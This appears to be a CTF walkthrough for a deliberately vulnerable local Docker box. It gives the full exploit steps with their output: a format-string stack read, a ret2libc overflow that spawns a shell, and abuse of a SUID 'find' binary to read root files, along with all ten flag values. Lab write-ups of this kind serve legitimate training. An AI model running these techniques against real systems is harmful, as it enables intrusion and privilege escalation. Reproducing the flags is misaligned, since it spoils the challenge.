# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually returned.

## Before you start

Build and run the box:

```
docker build -t coreburnd-intermediate -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7603:7603 -p 7703:7703 coreburnd-intermediate
```

Port 7603 is `coreburnd` (`HELP`, `NOTE <len>\n<len raw bytes>`,
`PROVE <hex>`, `ECHO <len>\n<len raw bytes>`). Port 7703 serves the
compiled binary over plain HTTP. This tier has two independent bugs,
each with its own checkpoint flag.

## Flag 1 -- recon

```
$ nc 127.0.0.1 7603
=== FENWICK SYSTEMS coreburnd (intermediate/formatleak build) ===
Recon flag: HLC{07f7f39089}
NX only on this build (no canary, no PIE). Challenge binary: GET /coreburnd on the file port.
Commands: HELP, NOTE <len>\n<len raw bytes>, PROVE <hex>, ECHO <len>\n<len raw bytes>
```

## Flag 2 -- embedded build tag

```
$ curl -s -o coreburnd http://127.0.0.1:7703/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{76926bad4e}
```

## Flag 3 -- format-string arbitrary read

`NOTE` passes your bytes straight into a `dprintf()`-style call with no
format-string sanitization, so a `%N$p` read pulls whatever sits in
that stack argument slot. The server plants a fixed, recognizable
sentinel (`0x1337133713371337`) right before the vulnerable call
specifically so you can confirm you've found the real bug and the
right argument index before trying anything riskier -- position 10
was found by scanning `%1$p`..`%N$p` until the sentinel showed up:

```
$ send: NOTE 5\n%10$p
note: 0x1337133713371337

$ send: PROVE 1337133713371337
CHECKPOINT: arbitrary read confirmed. Flag 3: HLC{3fafb59b0b}
```

## Flag 4 through Flag 10 -- ret2libc, then root

The second bug is `ECHO`'s stack overflow -- unchanged from the
beginner tier: same 72-byte offset to the saved return address, same
mitigation set (NX only, no canary/PIE), so the same non-PIE ret2libc
chain works, with addresses read straight out of the downloaded
binary:

```
$ objdump -d coreburnd | grep -A3 '<pop_rdi_gadget>:'
  40144d:  5f               pop    %rdi
  40144e:  c3               ret
$ objdump -d coreburnd | grep '<system@plt>:'
  401080 <system@plt>:
$ objdump -s -j .rodata coreburnd | grep -B1 "2f62696e"   # "/bin/sh..."
```

`pop_rdi=0x40144d`, the alignment `ret` at `0x40144e`, `system@plt`
at `0x401080`, and the binary's own `"/bin/sh -i <&4 >&4 2>&4"` string
in `.rodata`:

```
$ payload = b"A"*72 + pop_rdi + shell_cmd_addr + ret_gadget + system_plt
$ send: ECHO <len(payload)>\n<payload>

echo: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
/bin/sh: 0: can't access tty; job control turned off
$ cat /opt/run/exploit_confirmed.txt
HLC{587d35e798}                                                   # Flag 4

$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /home/svc_coreburn/user.txt
HLC{b77fb9915d}                                                   # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #4c:

- coreburnd on this unit still only has NX. Canary and PIE are still
  backlogged.
- The NOTE command's format-string bug was flagged in the last review
  and closed as "low severity, needs local access." Nobody checked
  whether that was true.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{70979a65a1}
```

Same SUID-`find` privesc as every prior tier:

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{23efd9e301}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{2c56fed9c5}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 3 of 8. The format-string bug
in NOTE was flagged in review and closed as "low severity, needs
local access." Canary and PIE are still on the backlog too. Someone
will fix all of it. Someone always says that.

Flag 9: HLC{fcad0e8ae0}

$ find /root -name root.txt -exec cat {} \;
HLC{6e0777652b}                                                   # Flag 10
```
